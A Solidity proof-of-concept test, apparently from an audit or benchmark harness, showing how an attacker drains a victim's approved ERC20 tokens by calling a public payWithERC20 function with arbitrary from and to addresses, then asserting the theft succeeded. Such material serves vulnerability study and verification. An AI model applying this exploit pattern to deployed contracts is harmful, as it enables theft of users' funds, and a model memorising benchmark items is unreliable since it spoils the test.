// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        // Normal setup: victim holds tokens and approves the protocol
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Attacker exploits the public payWithERC20 arbitrary from/to
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose");
    }
}
